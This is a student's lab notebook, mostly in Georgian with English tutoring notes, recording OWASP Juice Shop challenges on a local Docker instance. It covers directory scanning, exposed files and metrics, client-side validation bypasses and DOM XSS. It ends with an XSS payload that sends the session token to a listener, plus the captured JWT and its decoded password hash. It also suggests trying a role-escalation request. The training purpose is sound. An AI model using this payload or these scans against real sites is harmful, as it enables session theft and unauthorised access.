ვიწერთ owasp juice shop-ის image-ის და ვაინტალირებთ დოკერის კონტეინერში juice-shop

sudo docker pull bkimminich/juice-shop
sudo docker run -d --name juice-shop -p 127.0.0.1:3000:3000 bkimminich/juice-shop



---

მეილის ავტენტიფიკაცია არ აქვს რაც გინდა ჩაწერე
![[recon-angarishis-sheqmna.png]]

პაროლის სტანდარტები არ გააჩნია, ესენი მხოლოდ რეკომენდაციები(აქ პაროლია 123456789)
პაროლის შეცვლისას ავთენთიფიკაციას არ ითხოვს




----

იყენებს ანგულარს


------

### Confidential Document




![[Pasted image 20261118165903.png]]

ვამოწმებთ grub-ით იმ შესაძლო სააღალდეების სიას სადაც შეიძლება სამიზნე ფაილი ინახებოდეს.
**How to read what comes back — this is the real skill.** gobuster judges “does this exist?” by the **HTTP status code** of each response:

- `200` → exists and you can access it (this is what `/ftp` returns — jackpot).
- `301`/`302` → a redirect, usually means the path exists.
- `403` → it exists but access is forbidden (interesting — something’s there they’re hiding).
- `404` → not there (gobuster hides these by default).
შედეგი: 200 ანუ (არსებობს წვდომა დაშვებული) დააბრუნა არარსებული დირექტორიებისთვის
**What happened:** gobuster is telling you the server returns **`200` for URLs that don’t exist** (it tested a random GUID path and got `200`, length `9984`). That means status code is now useless for telling real from fake — everything looks like it exists.

**Why it happens — and this confirms your recon:** Juice Shop is a **single-page application** (the Angular app you saw in the bundle). Its server is configured with a **catch-all route**: for _any_ path it doesn’t recognize, it returns `index.html` with a `200` so the browser’s JavaScript router can handle the address client-side. That’s normal SPA behavior — but it means a naive directory scan gets fooled into thinking every path is live. The tell is that identical length: `9984` is the size of `index.html`, served over and over.

**The fix: filter by response size, not status.** Real backend endpoints like `/ftp` are served by the actual server (not the SPA fallback), so they return a _different_ length. Tell gobuster to treat the `9984`-byte response as “not found”:

bash

```bash
gobuster dir -u http://localhost:3000 -w /usr/share/wordlists/dirb/common.txt -t 50 --exclude-length 9984
```

![[Pasted image 20261118170414.png]]

ვარჩევთ პრიორიტეტულ სამიზნეს 200იანებიდან(ამოსაალი არსი რომ დოკუმნეტს ვეძებ)
![[Pasted image 20261118171305.png]]
![[bolo.png|552]]


**Lock these report notes for Confidential Document:**

- _Vulnerability:_ Sensitive Data Exposure via directory listing + broken access control — `/ftp` served a browsable index and `acquisitions.md` required no authentication.
- _Discovery:_ content discovery with gobuster; defeated the SPA wildcard using `--exclude-length 9984`; `/ftp` returned `200` with a directory listing.
- _Evidence:_ `conf_doc_scan.txt`, screenshot of the `/ftp` index, screenshot of the confidential document.
- _Impact:_ exposure of confidential acquisition plans → insider-trading / competitive risk.
- _Remediation:_ disable directory listing, move sensitive files out of web-accessible paths, enforce authN/authZ on document access.


**And bank this observation — that directory is a goldmine.** Scan the other filenames: `coupons_2013.md.bak`, `package.json.bak`, `incident-support.kdbx` (a KeePass vault), `eastere.gg`, `encrypt.pyc`, `suspicious_errors.yml`, a `quarantine/` folder. Those aren’t `.md` files, and if you try to open them you’ll hit a **403** — a file-type filter only allows `.md` and `.pdf`. _Bypassing_ that filter to grab the backups is a higher-star challenge for later. One `/ftp` listing just handed you the raw material for half a dozen future findings — that’s recon compounding.

----

## Web 3 sandbox

```javascript
{

path: `web3-sandbox`,

loadChildren: () => L$2(null, null, function*() {

return yield xN()

})

}
```

ამ კომპონენტს არ გააჩნია დაცვა(canActivate) და შეგვიძლია პირდაპირ გავხსნათ მისი gui ბრაუზერში.

![[web3-sandbox.png]]

**For your report, refine the Web3 Sandbox entry:**

- _Vulnerability:_ an experimental code sandbox (arbitrary contract authoring/deployment) exposed in production via an unlinked, unguarded route — broken access control + security misconfiguration.
- _Why it matters:_ exposed code-execution tooling expands the attack surface toward RCE, resource abuse, financial loss, and info disclosure.
- _Remediation:_ strip experimental features from production builds; if a sandbox must exist, isolate it, require authentication, and ensure it can’t touch funded wallets, internal networks, or the host.

----


## Exposed metrics

![[2026-11-21_16-05 1.png]]

gobusterით და შესაბამისი wordlist-ით ვამოწმებთ რომელ დირექტორიაშია საიტის მეტრიკა

![[metrics 1.png]]

პირველ რიგში ვამოწმებთ დაუცველ დირექტორიებს და მათგან ერთ0ერთი /metrics აღმოჩნდა სწორედ ჩვენთვის სასურველი მონაცემების საცავი.
**Report notes:**

- _Vulnerability:_ unauthenticated exposure of a Prometheus metrics endpoint (`/metrics`) — Observability / Security Misconfiguration failure.
- _Discovery:_ recognized the "monitoring system" hint → tried the Prometheus-convention path; confirmed blind via SecLists wordlist.
- _Impact:_ information disclosure — internal telemetry, versions, and usage patterns aid further attacks.
- _Remediation:_ restrict `/metrics` to the monitoring network/authenticated scrapers (firewall, auth, or a separate internal port); never expose it publicly.


-----------

## Zero Star

![[Screenshot_20261122_114219.png]]

შეუძლებელია მაღაზზისტვის 0 ვარსკვლავის დაწერა.

![[zero-succ.png]]

![[zero-succ-edited-response.png]]

**Zero Stars report notes — confirmed:**

- _Vulnerability:_ Improper Input Validation — the API accepted `rating:0`, outside the client-enforced 1–5 range.
- _Evidence:_ edited `POST /api/Feedbacks` with `rating:0` → `201 Created` response persisting `rating:0`.
- _Remediation:_ enforce rating bounds server-side.



----

## Repetitive Registration

The challenge name is a pun: _"Follow the **DRY** principle"_ = Don't Repeat Yourself. The registration form makes you type your password **twice** (password + repeat), and validates they match — **in the browser.**
The **DRY (Don't Repeat Yourself)** principle is ==a software development guideline stating that every piece of knowledge or logic in a system should have a single, clear, authoritative representation==.
**Report angle:** identical root cause to Zero Stars (client-side-only validation), different field — good for a "systemic input-validation weakness" theme rather than two isolated bugs.
ანუ, ამ და წინა შემთხვევაშიც ჩვენ ვადგენთ რომ ვებსაიტს არ გააჩნია server-side ვალიდაცია კონკრეტულ მიმართულებებზე და მუშაობს მხოლოდ client-side ვალიდაციით.
The application enforces certain input constraints (feedback rating bounds, password confirmation) only on the client. These are trivially bypassed via an intercepting proxy, as the server does not re-validate them. Other inputs (CAPTCHA, email uniqueness) are validated server-side, indicating inconsistent validation coverage rather than a complete absence.




პირველ რიგში ვავსებთ რეგისტრაციის ფორმას და ვარეგისტრირებთ მომხმარებელს ყველა წესის დაცვით. ამას ვაკეთებთ burpsუიte-ის ბრაუზერში.
![[1-fill registration form.png]]

ჩვენს მიერ გაგზავნირი რეგისტრაციის მოთხოვნა burpsuite-ში(POST /api/Users)
![[2-registration request.png]]

ეს მოთხოვნა გადაქვავაქვს რეპეტერში, ვაედიტებთ და ვაგზავნიტ ხელახლა. დაბრუნებულ პასუხში ჩანს რომ მოთხოვნა წარმატებით გაიგზავნა.

![[4-edited request.png]]

**Two things worth banking:**

- **A thread to pull later:** notice the response includes `"role":"customer"`. The registration endpoint _sets_ your role. A natural question — _what if I add `"role":"admin"` to the request?_ That's privilege escalation via **mass assignment**, and it's a higher-star challenge. Don't do it now, but write "revisit role field" in your notes; it's the same muscle you just built.
- **Mass Dispel check:** flip back to the Juice Shop browser tab. You've likely got several "challenge solved" notifications stacked now (Exposed Metrics, Zero Stars, Repetitive Registration). Look for a **dismiss-all** control and clear them together — that should bag Mass Dispel. Tell me if you see it.

-----

## Missing Encoding

![[Pasted image 20261201124610.png]]

აღნიშნული ფოტო არ არის ბოლომდე ჩატვირთული.
broken image is a _lead_: it proves the app has sloppy encoding hygiene, which tells you to go test encoding everywhere that matters. That's how a trivial-looking anomaly turns into a serious finding.

In a URL, `#` ==starts a **fragment identifier** (also called a **hash** or **anchor**), which points your browser to a specific section or element inside a page rather than requesting a new page from the server==. 

How It Works

- **Browser-only handling:** Everything after `#` stays in the browser and isn't sent to the web server.

- **Page jumping:** When a page loads, the browser looks for an element with a matching `id` (or older `name`) and scrolls straight to it.

- The file **genuinely exists** on the server with `#` in its real name (`ᓚᘏᗢ-#zatschi-#whoneedsfourlegs-...jpg`).
- The app built the `<img src>` by dropping that **raw filename straight into the URL** — no encoding.
- Because **`#` is a reserved character** (fragment delimiter), the browser read the URL as "path = everything before the first `#`, fragment = the rest" and only requested `.../ᓚᘏᗢ-`.
- The server has no file by that truncated name → **broken image**.
- Your fix (`#` → `%23`) tells the browser "this `#` is _data_, part of the filename — not syntax," so the full path reaches the server and the image loads.

assets/public/images/uploads/
ᓚᘏᗢ-#zatschi-#whoneedsfourlegs-1572600969477.jpg - ფაილის სრული სახელი
fix: ᓚᘏᗢ-%23zatschi-%23whoneedsfourlegs-1572600969477.jpg => ვაკეთებთ ფოტოს პირდაპირ მოთხოვნას: http://localhost:3000/assets/public/images/uploads/ᓚᘏᗢ-%23zatschi-%23whoneedsfourlegs-1572600969477.jpg

![[3 - inspectshi chasworebuli.png]]

![[2 - direct request with fixed link.png]]

## DOM XSS

**DOM-based XSS** — the vulnerability is entirely in the **client-side JavaScript.** The Angular app grabs your search term and writes it into the DOM (the live page) without sanitizing it. The server may **never even see the payload** — it's the browser's own JS that builds the dangerous HTML. That's why it's "DOM" XSS.

საიტი არ ახდენს მომხმარებლის მიერ საძიებო ველში შეყვანილი ინფორმაციის ვალიდაციას

საძიებო ველში შეგვყავს შემდეგი payload: 

![[Pasted image 20261202141026.png]]


## XSS მომხმარებლის მონაცემები


იგივე მეთოდზე დაფუძნებით შევიძლია მომხმარებლის მონცემების მოპოვება

![[Pasted image 20261202134032.png]]

![[Pasted image 20261202135223.png]]

payload - <iframe src="javascript:fetch('http://localhost:9999/?d='+encodeURIComponent(localStorage.getItem('token')))">

ვქმნით listener-ს ტერმინალში(python3 -m http.server 9999)

Serving HTTP on 0.0.0.0 port 9999 (http://0.0.0.0:9999/) ...
127.0.0.1 - - [02/Dec/2026 13:36:44] "GET /?d=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNiwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imphbm9hbmFuaWR6ZUB2YWkiLCJwYXNzd29yZCI6IjZlYmU3NmM5ZmI0MTFiZTk3YjNiMGQ0OGI3OTFhN2M5Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0xNyAxOTo1OTo0My4xNjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0xNyAyMDowMTo0OC43MDcgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQ5NDU3MzZ9.aFSGCPWuOSQjqbOgVgGFuwhesyfxZReyPRIs9OJ801YawSsM1vDbl9OrnlFf2M_OmiocRYpevhG7dVPkXP3h1lrvSMzngDWg_1ZkNCRFrSG_1qphv_9UpJAvGjihCY8pnv4eQPxFi0-hidzDx3CUVLSDx_5hUUnUEPpbjCNQfjE HTTP/1.1" 200 -

შემდეგ ამ ტოკენს გავშიფრავთ jwt.io-ზე


{
  "data": {
    "id": 26,
    "username": "",
    "email": "janoananidze@vai",
    "password": "6ebe76c9fb411be97b3b0d48b791a7c9",
    "role": "customer",
    "deluxeToken": "",
    "lastLoginIp": "0.0.0.0",
    "profileImage": "/assets/public/images/uploads/default.svg",
    "totpSecret": "",
    "isActive": true,
    "createdAt": "2026-11-17 19:59:43.162 +00:00",
    "updatedAt": "2026-11-17 20:01:48.707 +00:00",
    "deletedAt": null
  },
  "bid": 6,
  "iat": 1794945736
}





